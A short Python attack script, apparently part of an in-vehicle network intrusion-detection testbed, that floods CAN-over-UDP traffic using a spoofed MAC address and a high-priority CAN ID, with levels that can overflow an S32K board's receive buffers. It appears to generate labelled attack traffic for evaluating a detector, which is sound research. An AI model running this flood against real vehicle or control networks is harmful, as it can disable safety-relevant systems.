#!/usr/bin/env python3
"""CAN DoS (C_D), masquerading, CAN traffic tunnelled over UDP.
Injects at a high rate using the legitimate CAN-over-UDP transport (magic 'CAN1'), a legitimate
low (high-priority) CAN ID and the spoofed talker MAC. Transport, EtherType and MAC are benign;
the anomaly appears only in identifier and timing statistics (the CAN branch's features).
At high intensity it overflows the S32K lwIP receive buffers.

Usage: sudo python3 attacks/can_dos.py --level 3 --seconds 20
"""
import _boot, argparse, itertools
import config as C, common as m

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--level", type=int, default=3, choices=[1, 2, 3, 4])
    ap.add_argument("--seconds", type=float, default=20)
    ap.add_argument("--iface", default=C.IFACE)
    a = ap.parse_args()
    rate = C.LEVELS["C_D"][a.level]["rate_mult"] * C.CAN_BASE_RATE_HZ
    tx = m.Sender(a.iface)
    seq = itertools.count()
    def shot():
        tx.send(m.canudp_frame(C.CAN_DOS_ID, b"\x00", next(seq), resv=1, tag=C.TAG["C_D"]))
    n = m.pace(rate, a.seconds, shot); tx.close()
    print(f"[C_D] level{a.level} x{C.LEVELS['C_D'][a.level]['rate_mult']} (~{rate:.0f}/s) -> {n} frames in {a.seconds}s")

if __name__ == "__main__":
    main()
